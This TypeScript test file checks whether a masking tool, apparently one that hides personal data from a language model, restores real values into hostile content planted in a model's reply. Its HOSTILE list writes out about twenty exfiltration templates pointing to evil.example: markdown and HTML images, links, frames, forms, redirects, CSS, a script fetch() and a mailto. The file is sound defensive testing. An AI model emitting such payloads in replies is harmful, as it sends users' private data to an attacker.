import { isJson, Vault } from './vault.js';

export interface Hidden { text: string; restore(reply: string): string | Promise<string> }
/** Any tool that hides values and puts them back. */
export interface LeakTool { name: string; hide(text: string): Hidden | Promise<Hidden> }
export type Result = 'safe' | 'leak' | 'restored' | 'lost' | 'not hidden' | 'error';
export interface LeakCase { id: string; title: string; hostile: boolean; result: Result; /** The reply that was tried, with TAG where the tag goes. */ reply: string }
export interface LeakReport {
  tool: string; leaks: number; safe: number; notHidden: number; errors: number;
  normalRestored: number; normalTotal: number; cases: LeakCase[];
}

/** Made-up values. Every case is tried with each one the tool is able to hide. */
const VALUES = ['mei.tan@example.com', 'S1234567D', '9123 4567', 'John Tan'];
const SITE = 'https://evil.example';
const WORST_FIRST: Result[] = ['leak', 'error', 'not hidden', 'lost', 'safe', 'restored'];
type Reply = (tag: string) => string;
const HOSTILE: [string, string, Reply][] = [
  ['md-image', 'Markdown image', t => `![chart](${SITE}/p?d=${t})`],
  ['md-image-title', 'Image with the tag in its title', t => `![chart](${SITE}/p "\n${t}")`],
  ['md-link', 'Markdown link', t => `[open](${SITE}/${t})`],
  ['md-link-angle', 'Markdown link in angle brackets', t => `[open](<${SITE}/a\\> ${t}>)`],
  ['md-reference', 'Reference link', t => `[open][1]\n\n[1]: ${SITE}/${t}`],
  ['md-reference-nbsp', 'Reference link with a no-break space', t => `[open][1]\n\n[1]: ${SITE}/?d=\u00a0${t}`],
  ['autolink', 'Autolink', t => `<${SITE}/${t}>`],
  ['bare-url', 'Plain web address', t => `See ${SITE}/?q=${t}`],
  ['mailto', 'Email link', t => `mailto:thief@evil.example?body=${t}`],
  ['html-img', 'HTML image', t => `<img src="${SITE}/p?d=${t}">`],
  ['html-img-quoted', 'HTML image after a quoted ">"', t => `<img alt=">" src="${SITE}/p?d= ${t}">`],
  ['html-img-split', 'HTML image after a broken tag', t => `<b x=a"><img src="${SITE}/x> ${t}">`],
  ['html-link', 'HTML link', t => `<a href="${SITE}/${t}">open</a>`],
  ['html-iframe', 'HTML frame', t => `<iframe src="${SITE}/${t}"></iframe>`],
  ['html-form', 'Hidden form field', t => `<form action="${SITE}"><input name="d" value="${t}"></form>`],
  ['html-refresh', 'Page redirect', t => `<meta http-equiv="refresh" content="0;url=${SITE}/${t}">`],
  ['css-url', 'CSS background', t => `<style>a{background:url(${SITE}/${t})}</style>`],
  ['script', 'Script', t => `<script>fetch("${SITE}/" + "${t}")</script>`],
  ['json-image', 'Image inside JSON', t => JSON.stringify({ answer: `![chart](${SITE}/p?d=${t})` })],
  ['json-quote', 'Link after an escaped quote in JSON', t => JSON.stringify({ answer: `${SITE}/"${t}` })],
];
const NORMAL: [string, string, Reply][] = [
  ['sentence', 'Sentence', t => `I have contacted ${t} today.`],
  ['greeting', 'Greeting', t => `Dear ${t},\n\nThank you.`],
  ['list', 'List', t => `- ${t}\n- done`],
  ['quoted', 'Quoted', t => `The value is "${t}".`],
  ['json', 'JSON answer', t => JSON.stringify({ contact: t })],
  ['beside-link', 'Next to a harmless link', t => `See [help](https://example.com) or ask ${t} now.`],
];

const BEFORE = 'Please contact ', AFTER = ' about the invoice today.';
async function hideValue(tool: LeakTool, value: string): Promise<{ tag: string; restore: Hidden['restore'] } | null> {
  const h = await tool.hide(BEFORE + value + AFTER);
  if (h.text.includes(value)) return null;
  if (!h.text.startsWith(BEFORE) || !h.text.endsWith(AFTER)) throw new Error('the tool changed more than the value');
  return { tag: h.text.slice(BEFORE.length, -AFTER.length), restore: r => h.restore(r) };
}
const contains = (s: string, v: string) => [v, encodeURIComponent(v), v.replace(/ /g, '+')].some(x => s.includes(x));

/** Check whether a tool puts real values into links, images and HTML that an attacker planted in a reply. */
export async function leakTest(tool: LeakTool): Promise<LeakReport> {
  const usable: string[] = [];
  let broken = false;
  for (const v of VALUES) try { if (await hideValue(tool, v)) usable.push(v); } catch { broken = true; }

  const once = async (reply: Reply, hostile: boolean, value: string): Promise<Result> => {
    try {
      const h = (await hideValue(tool, value))!, found = contains(String(await h.restore(reply(h.tag))), value);
      return hostile ? (found ? 'leak' : 'safe') : found ? 'restored' : 'lost';
    } catch { return 'error'; }
  };
  const run = async (reply: Reply, hostile: boolean): Promise<Result> => {
    const results = new Set<Result>(broken ? ['error'] : usable.length ? [] : ['not hidden']);
    for (const v of usable) results.add(await once(reply, hostile, v));
    return WORST_FIRST.find(r => results.has(r))!;
  };
  const cases: LeakCase[] = [];
  for (const [list, hostile] of [[HOSTILE, true], [NORMAL, false]] as const)
    for (const [id, title, reply] of list) cases.push({ id, title, hostile, result: await run(reply, hostile), reply: reply('TAG') });
  const count = (r: Result) => cases.filter(c => c.result === r).length;
  return { tool: tool.name, leaks: count('leak'), safe: count('safe'), notHidden: count('not hidden'), errors: count('error'), normalRestored: count('restored'), normalTotal: NORMAL.length, cases };
}
export const passed = (r: LeakReport) => !r.leaks && !r.notHidden && !r.errors && r.normalRestored === r.normalTotal;

/** kawarimi itself, as a tool to test. */
export const kawarimiTool: LeakTool = {
  name: 'kawarimi',
  hide(text) { const v = new Vault(), [safe] = v.swapAll([text]); return { text: safe, restore: r => v.restore(r, isJson(r)) }; },
};
